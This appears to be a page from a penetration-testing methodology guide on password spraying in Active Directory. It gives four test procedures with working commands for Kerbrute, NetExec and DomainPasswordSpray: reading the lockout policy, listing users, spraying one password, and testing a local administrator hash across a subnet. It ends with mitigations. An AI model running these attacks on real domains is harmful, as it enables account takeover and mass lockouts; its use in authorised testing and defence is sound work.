[Home](../README.md) / [Active Directory](README.md) / Active Directory: First access

# Password spraying

| Reference | Details |
|---|---|
| **Summary** | One common password is tried against many accounts. |
| **Impact** | Access to one or more domain accounts. |
| **Typical severity** | High |
| **CWE** | [CWE-521](https://cwe.mitre.org/data/definitions/521.html), [CWE-307](https://cwe.mitre.org/data/definitions/307.html) |
| **Tools** | Kerbrute, NetExec, DomainPasswordSpray |
| **Remediation** | Block common passwords and require multi-factor authentication. |
| **Practice** | 4 step-by-step tests |

## What it is

Normal guessing tries many passwords on one account and locks it. Spraying tries one password on many accounts and waits before the next one.

> **Warning:** Read the password policy first. A mistake can lock out the whole company.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Read the password policy</b></summary>

**Goal:** Learn the lockout limit and reset time.

**Method:** Use an account, a null session or a domain host.

**Steps**

1. With an account:

```bash
nxc smb DC_IP -u USER -p 'PASSWORD' --pass-pol
```

2. On a domain host:

```cmd
net accounts /domain
```

3. Note the lockout threshold and the reset counter. Fine-grained policies can be stricter for some users.
4. If you cannot read the policy, ask the client.

</details>

<details>
<summary><b>Test 2: Create the target list</b></summary>

**Goal:** List valid accounts that are not close to lockout.

**Method:** Read users with their failed login count.

**Steps**

1. Read the users:

```bash
nxc smb DC_IP -u USER -p 'PASSWORD' --users
```

2. Remove disabled accounts and accounts with a high `badpwdcount`.
3. Save the list, the time and the password for each round.

</details>

<details>
<summary><b>Test 3: Run one round</b></summary>

**Goal:** Check for a common password.

**Method:** Try one password on all users, then wait longer than the reset time.

**Steps**

1. From Linux:

```bash
kerbrute passwordspray -d example.local --dc DC_IP valid-users.txt 'PASSWORD'
nxc smb DC_IP -u valid-users.txt -p 'PASSWORD' --continue-on-success
```

2. From a domain host. This tool removes accounts that are near lockout:

```powershell
Import-Module .\DomainPasswordSpray.ps1
Invoke-DomainPasswordSpray -Password 'PASSWORD' -OutFile result.txt
```

3. Stop when you have one valid account, unless more are agreed.

</details>

<details>
<summary><b>Test 4: Check reuse of the local administrator password</b></summary>

**Goal:** Find hosts with the same local administrator password.

**Method:** Test one known hash as a local account.

**Steps**

1. Use `--local-auth`, so that the domain account is not locked:

```bash
nxc smb 192.0.2.0/24 --local-auth -u administrator -H NT_HASH
```

2. Report the number of hosts. Windows LAPS fixes this.

</details>

## Mitigation

- Block common and company-related passwords with Microsoft Entra Password Protection.
- Use multi-factor authentication.
- Alert on many failures from one source: events 4625, 4771 and 4776.

---

Previous: [LLMNR and NBT-NS poisoning](04-llmnr-poisoning.md) | Next: [Security controls](06-security-controls.md)
